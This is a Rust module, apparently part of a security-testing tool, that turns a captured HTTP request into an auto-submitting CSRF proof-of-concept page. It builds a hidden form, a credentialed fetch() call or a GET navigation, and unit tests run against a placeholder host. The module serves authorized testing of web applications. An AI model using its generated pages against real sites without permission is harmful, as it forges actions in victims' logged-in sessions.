//! CSRF proof-of-concept generator.
//!
//! From a captured state-changing request, emit an auto-submitting HTML PoC
//! that fires the request cross-site on load:
//! - a `<form>` for form/urlencoded bodies (the classic CSRF case), or
//! - a `fetch()` variant for JSON / custom content types (noting that
//!   CORS/preflight may block it — an honesty the Copilot can relay).

use bytes::Bytes;

use crate::escape_attr;

/// The captured request to build a PoC from.
#[derive(Debug, Clone)]
pub struct CsrfInput {
    pub method: String,
    pub url: String,
    pub headers: Vec<(String, String)>,
    pub body: Bytes,
}

/// Which PoC strategy was chosen.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CsrfStrategy {
    /// Auto-submitting HTML form (form/urlencoded body, form-safe headers).
    Form,
    /// `fetch()` call (JSON / custom content type) — may be blocked by CORS.
    Fetch,
    /// A GET request: a simple image/link auto-navigation.
    Get,
}

impl CsrfStrategy {
    pub fn as_str(self) -> &'static str {
        match self {
            CsrfStrategy::Form => "form",
            CsrfStrategy::Fetch => "fetch",
            CsrfStrategy::Get => "get",
        }
    }
}

/// The generated PoC.
#[derive(Debug, Clone)]
pub struct CsrfPoc {
    pub html: String,
    pub strategy: CsrfStrategy,
    /// A caveat to surface (e.g. CORS may block a fetch PoC); empty if none.
    pub note: String,
}

fn header<'a>(headers: &'a [(String, String)], name: &str) -> Option<&'a str> {
    headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case(name))
        .map(|(_, v)| v.as_str())
}

fn content_type(headers: &[(String, String)]) -> String {
    header(headers, "content-type")
        .unwrap_or("")
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase()
}

/// Parse an `a=1&b=2` urlencoded body into decoded pairs.
fn parse_form(body: &[u8]) -> Vec<(String, String)> {
    let s = String::from_utf8_lossy(body);
    s.split('&')
        .filter(|p| !p.is_empty())
        .map(|p| {
            let (k, v) = p.split_once('=').unwrap_or((p, ""));
            (url_decode(k), url_decode(v))
        })
        .collect()
}

fn url_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        match b[i] {
            b'+' => out.push(b' '),
            b'%' if i + 2 < b.len() => {
                let hi = (b[i + 1] as char).to_digit(16);
                let lo = (b[i + 2] as char).to_digit(16);
                if let (Some(h), Some(l)) = (hi, lo) {
                    out.push((h * 16 + l) as u8);
                    i += 2;
                } else {
                    out.push(b'%');
                }
            }
            c => out.push(c),
        }
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Build a CSRF PoC for the given captured request.
pub fn csrf_poc(input: &CsrfInput) -> CsrfPoc {
    let method = input.method.to_ascii_uppercase();
    let ct = content_type(&input.headers);

    if method == "GET" {
        return get_poc(input);
    }

    let form_safe_ct = ct.is_empty()
        || ct == "application/x-www-form-urlencoded"
        || ct == "multipart/form-data"
        || ct == "text/plain";

    if form_safe_ct {
        form_poc(input, &method)
    } else {
        fetch_poc(input, &method, &ct)
    }
}

fn get_poc(input: &CsrfInput) -> CsrfPoc {
    let url = escape_attr(&input.url);
    let html = format!(
        "<!doctype html>\n<html>\n<head><meta charset=\"utf-8\"><title>CSRF PoC</title></head>\n<body>\n  <!-- Auto-navigates to the target on load (GET CSRF). -->\n  <img src=\"{url}\" alt=\"\" style=\"display:none\">\n  <script>location = \"{url}\";</script>\n</body>\n</html>\n"
    );
    CsrfPoc {
        html,
        strategy: CsrfStrategy::Get,
        note: String::new(),
    }
}

fn form_poc(input: &CsrfInput, method: &str) -> CsrfPoc {
    let action = escape_attr(&input.url);
    let fields = parse_form(&input.body);
    let mut inputs = String::new();
    for (k, v) in &fields {
        inputs.push_str(&format!(
            "    <input type=\"hidden\" name=\"{}\" value=\"{}\">\n",
            escape_attr(k),
            escape_attr(v)
        ));
    }
    // HTML forms only support GET/POST; a non-POST state-changing method
    // (PUT/PATCH/DELETE) can't be reproduced by a pure form, so note it.
    let (form_method, note) = if method == "POST" {
        ("POST".to_string(), String::new())
    } else {
        (
            "POST".to_string(),
            format!(
                "Original method was {method}; HTML forms can only send GET/POST, \
                 so this PoC sends POST. If the endpoint requires {method}, use the \
                 fetch strategy (which may be blocked by CORS)."
            ),
        )
    };
    let html = format!(
        "<!doctype html>\n<html>\n<head><meta charset=\"utf-8\"><title>CSRF PoC</title></head>\n<body onload=\"document.forms[0].submit()\">\n  <!-- Auto-submitting cross-site form. -->\n  <form action=\"{action}\" method=\"{form_method}\">\n{inputs}    <input type=\"submit\" value=\"Submit\">\n  </form>\n</body>\n</html>\n"
    );
    CsrfPoc {
        html,
        strategy: CsrfStrategy::Form,
        note,
    }
}

fn fetch_poc(input: &CsrfInput, method: &str, ct: &str) -> CsrfPoc {
    let url = js_string(&input.url);
    let body_str = String::from_utf8_lossy(&input.body);
    let body_js = js_string(&body_str);
    let ct_hdr = if ct.is_empty() {
        "application/json"
    } else {
        ct
    };
    let html = format!(
        "<!doctype html>\n<html>\n<head><meta charset=\"utf-8\"><title>CSRF PoC</title></head>\n<body>\n  <!-- Cross-site fetch PoC. NOTE: a non-simple Content-Type triggers a\n       CORS preflight; without permissive CORS on the target this is blocked\n       by the browser. Included for completeness. -->\n  <script>\n    fetch({url}, {{\n      method: {method:?},\n      credentials: \"include\",\n      headers: {{ \"Content-Type\": {ct_hdr:?} }},\n      body: {body_js}\n    }});\n  </script>\n</body>\n</html>\n"
    );
    CsrfPoc {
        html,
        strategy: CsrfStrategy::Fetch,
        note: "Content-Type is not form-safe, so this uses fetch(); a CORS \
               preflight may block it unless the target allows cross-origin \
               credentialed requests."
            .to_string(),
    }
}

/// Minimal JS string literal (double-quoted) escaper.
fn js_string(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('"');
    for c in s.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '<' => out.push_str("\\x3C"), // avoid closing the <script>
            _ => out.push(c),
        }
    }
    out.push('"');
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn input(method: &str, ct: Option<&str>, body: &[u8]) -> CsrfInput {
        let mut headers = vec![("Host".to_string(), "t.example".to_string())];
        if let Some(ct) = ct {
            headers.push(("Content-Type".to_string(), ct.to_string()));
        }
        CsrfInput {
            method: method.to_string(),
            url: "https://t.example/change".to_string(),
            headers,
            body: Bytes::copy_from_slice(body),
        }
    }

    #[test]
    fn form_encoded_becomes_autosubmit_form() {
        let poc = csrf_poc(&input(
            "POST",
            Some("application/x-www-form-urlencoded"),
            b"user=root&role=admin",
        ));
        assert_eq!(poc.strategy, CsrfStrategy::Form);
        assert!(poc.html.contains("document.forms[0].submit()"));
        assert!(poc.html.contains(r#"name="user" value="root""#));
        assert!(poc.html.contains(r#"name="role" value="admin""#));
        assert!(poc.html.contains(r#"action="https://t.example/change""#));
    }

    #[test]
    fn json_becomes_fetch() {
        let poc = csrf_poc(&input("POST", Some("application/json"), br#"{"a":1}"#));
        assert_eq!(poc.strategy, CsrfStrategy::Fetch);
        assert!(poc.html.contains("fetch("));
        assert!(poc.html.contains("credentials: \"include\""));
        assert!(!poc.note.is_empty());
    }

    #[test]
    fn get_becomes_navigation() {
        let poc = csrf_poc(&input("GET", None, b""));
        assert_eq!(poc.strategy, CsrfStrategy::Get);
        assert!(poc.html.contains("location ="));
    }

    #[test]
    fn put_form_safe_body_notes_method_downgrade() {
        let poc = csrf_poc(&input(
            "PUT",
            Some("application/x-www-form-urlencoded"),
            b"x=1",
        ));
        assert_eq!(poc.strategy, CsrfStrategy::Form);
        assert!(poc.note.contains("PUT"));
    }

    #[test]
    fn attribute_values_are_escaped() {
        let poc = csrf_poc(&input(
            "POST",
            Some("application/x-www-form-urlencoded"),
            b"q=%22%3E%3Cscript%3E",
        ));
        assert!(!poc.html.contains("<script>"), "payload must be escaped");
        assert!(poc.html.contains("&lt;script&gt;") || poc.html.contains("&quot;"));
    }
}
